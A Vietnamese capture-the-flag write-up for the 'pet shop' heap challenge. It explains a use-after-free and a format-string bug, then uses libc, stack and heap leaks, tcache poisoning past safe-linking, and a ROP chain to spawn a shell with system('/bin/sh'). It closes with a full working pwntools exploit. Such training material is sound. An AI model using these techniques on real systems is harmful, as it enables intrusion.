# pet shop---Write-up-----KCSC Recruitment 2027
Hướng dẫn cách giải bài pet shop cho anh em mới chơi pwnable.

**Author:** Nguyễn Cao Nhân aka Nhân Sigma

**Category:** Binary Exploitation

**Date:** 21/12/2026

## 1. Mục tiêu

Giờ hãy đọc code và tìm bug thôi

```C
int sell_pet()
{
  signed int v1; // [rsp+Ch] [rbp-4h]

  puts("Slot [0-1]: ");
  v1 = get_int();
  if ( (unsigned int)v1 <= 1 && *((_QWORD *)&pet_inventory + v1) )
  {
    free(*((void **)&pet_inventory + v1));          // UAF
    money += *(_DWORD *)(*((_QWORD *)&pet_inventory + v1) + 60LL);
    return puts("Sold! :((");
  }
  else
  {
    puts("Invalid slot");
    return -1;
  }
}
```

```C
__int64 edit_pet()
{
  signed int v1; // [rsp+Ch] [rbp-4h]

  puts("Slot [0-1]: ");
  v1 = get_int();
  if ( (unsigned int)v1 <= 1 && *((_QWORD *)&pet_inventory + v1) )
  {
    printf("Current pet name: %s\n", *((const char **)&pet_inventory + v1));
    printf("Description: %s\n", (const char *)(*((_QWORD *)&pet_inventory + v1) + 10LL));
    puts("New pet name:");
    input_read(10LL, *((_QWORD *)&pet_inventory + v1));
    puts("New description:");
    input_read(48LL, *((_QWORD *)&pet_inventory + v1) + 10LL);
    printf("Your pet name changed to:");
    printf(*((const char **)&pet_inventory + v1));        // Format String
    putchar(10);
    return 0LL;
  }
  else
  {
    puts("Invalid slot");
    return 0xFFFFFFFFLL;
  }
}
```

Mình sẽ dựng struct giả lập chunk

```C
struct pet_inventory{
        char pet_name[10];
        char description[48];
};
pet_inventory pet_inventory[2];
```

Chú ý thêm 1 hàm đó là 

```C
__int64 __fastcall input_read(int a1, void *a2)
{
  int v3; // [rsp+1Ch] [rbp-4h]

  printf("> ");
  v3 = read(0, a2, (unsigned int)(a1 - 1));
  if ( v3 < 0 )
    exit(1);
  *((_BYTE *)a2 + v3) = 0;
  return (unsigned int)v3;
}
```

Nó sẽ auto thêm 1 byte null vào cuối chuỗi ghi. Cái này rất quan trọng cho giai đoạn cuối là ghi ROPchain vào RIP.

Đầu tiên là lỗi **UAF** cho phép ta sửa được fd của `tcache` từ đó có thể malloc bất kì đâu. Tiếp theo là lỗi **Format String** giúp ta leak được **Libc** và **Stack**.

Cái **Format String** nhìn hơi khó nhưng mình sẽ ghi ngắn gọn dễ hiểu ở đây : `printf(pet_inventory[]->name)`

Ờ thì bài chỉ có nhiêu đó thôi chứ biết sao giờ 🐧.

## 2. Cách thực thi

Đầu tiên ta sẽ tận dụng lỗi **Format String** để leak **Libc** và **Stack** đã. Thì đây là stack frame của nó, các bạn có thể tự tính nhẩm offset của nó nha

<img width="1131" height="455" alt="image" src="https://github.com/user-attachments/assets/da53c552-00c8-461f-9119-47ac73d17d6d" />

```Python
buy(0)

edit(0, b'%13$p', b'A' * 8)

p.recvuntil(b'Your pet name changed to:')
leak_libc = int(p.recv(14), 16)
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a1ca
log.success(f'Libc Base : {hex(libc.address)}')

edit(0, b'%8$p', b'A' * 8)

p.recvuntil(b'Your pet name changed to:')
rbp = int(p.recv(14), 16)
log.success(f'RBP : {hex(rbp)}')
```

Sau khi có đủ **Libc** và **Stack** thì ta sẽ tìm **Heap**, cái này cũng cực kì quan trọng bởi vì muốn fd trỏ vào địa chỉ ta muốn thì ta cần mã hóa nó với **Heap** thì mới bypass được **Safe Linking**.

Bởi vì ta có **UAF** nên khi ta `sell()` thì ta vẫn sử dụng nó được và gọi `edit()` để leak **Heap** thông qua `printf("Current pet name: %s\n", *((const char **)&pet_inventory + v1));`

```Python
sell(0)

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'> ', b'0')

p.recvuntil(b'Current pet name: ')
leak_heap = u64(p.recv(5) + b'\x00\x00\x00')
heap = leak_heap << 12
log.success(f'Heap : {hex(heap)}')
```

Sau khi có đủ xong hết thì ta sẽ thực hiện các thao tác sau đây : Malloc lần lượt A và B, free B sau đó là A, sửa fd của B. Lúc này thì sau khi malloc lần 1 để rút B ra thì lần malloc tiếp theo thay vì trỏ vào A thì nó trỏ vào địa chỉ ta muốn ghi vào

```Python
p.sendafter(b'> ', b'A')
p.sendafter(b'> ', b'B')

buy(0)
buy(1)

sell(1)
sell(0)

target = ( rbp - 0x10 ) ^ ( heap >> 12 )
edit(0, p64(target), b'B')
```

<img width="773" height="95" alt="image" src="https://github.com/user-attachments/assets/ca26dcaa-a0b7-4a34-a0c8-55353bfd620c" />

Giờ là khúc quan trọng nhất, nhớ hàm `input_read()` không ? Nó sẽ auto chèn byte null vào cuối. Mọi chuyện sẽ bình thường nếu `pet_inventory[]->name` không ghi là 10 byte. Nó sẽ bị lỡ cỡ, thế nên mình sẽ lùi RBP đi 0x10 byte, 1 phần là vừa vẫn aligned để malloc và 1 phần để có thể ghi phần đệm và ghi ROPchain vào RIP.

```Python
payload = b'A' * 6
payload += p64(0xdeadbeef)
payload += p64(libc.address + 0x993d5)
payload += p64(next(libc.search(b"/bin/sh\x00")))
payload += p64(libc.address + 0x2882f)
payload += p64(libc.symbols['system'])

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'> ', b'0')
p.sendafter(b'> ', b'A')
p.sendafter(b'> ', payload)

p.sendlineafter(b'> ', b'4')
```

<img width="1075" height="231" alt="image" src="https://github.com/user-attachments/assets/abb4fb73-1662-469b-8dbd-8eacd6ee93a2" />

Sẽ có vài người thắc mắc là bài này có **Canary** mà sao ghi vậy được ? Thì nhìn kĩ vào hàm `main()` nó không có gọi **Canary** tức là có dòng `unsigned __int64 v4; // [rsp+28h] [rbp-8h]` và `v4 = __readfsqword(0x28u);` nên cái **Canary** đó tượng trưng cho đẹp thôi.

Vậy là xong, bài này là 1 bài Heap basic thôi không có gì quá khó cả. 🐧

## 3. Exploit

```Python
from pwn import *

exe = ELF("pet_shop_patched")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.39.so")

context.binary = exe

p = process('./pet_shop_patched')
# p = remote('62.171.183.36', 30014)

def buy(idx):
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'> ', b'1')
    p.sendlineafter(b'> ', str(idx).encode())

def sell(idx):
    p.sendlineafter(b'> ', b'2')
    p.sendlineafter(b'> ', str(idx).encode())

def edit(idx, name, description):
    p.sendlineafter(b'> ', b'3')
    p.sendlineafter(b'> ', str(idx).encode())
    p.sendafter(b'> ', name)
    p.sendafter(b'> ', description)

buy(0)

edit(0, b'%13$p', b'A' * 8)

p.recvuntil(b'Your pet name changed to:')
leak_libc = int(p.recv(14), 16)
log.success(f'Leak Libc : {hex(leak_libc)}')
libc.address = leak_libc - 0x2a1ca
log.success(f'Libc Base : {hex(libc.address)}')

edit(0, b'%8$p', b'A' * 8)

p.recvuntil(b'Your pet name changed to:')
rbp = int(p.recv(14), 16)
log.success(f'RBP : {hex(rbp)}')

sell(0)

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'> ', b'0')

p.recvuntil(b'Current pet name: ')
leak_heap = u64(p.recv(5) + b'\x00\x00\x00')
heap = leak_heap << 12
log.success(f'Heap : {hex(heap)}')

p.sendafter(b'> ', b'A')
p.sendafter(b'> ', b'B')

buy(0)
buy(1)

sell(1)
sell(0)

target = ( rbp - 0x10 ) ^ ( heap >> 12 )
edit(0, p64(target), b'B')

buy(1)
buy(0)

payload = b'A' * 6
payload += p64(0xdeadbeef)
payload += p64(libc.address + 0x993d5)
payload += p64(next(libc.search(b"/bin/sh\x00")))
payload += p64(libc.address + 0x2882f)
payload += p64(libc.symbols['system'])

p.sendlineafter(b'> ', b'3')
p.sendlineafter(b'> ', b'0')
p.sendafter(b'> ', b'A')
p.sendafter(b'> ', payload)

p.sendlineafter(b'> ', b'4')

p.interactive()
```

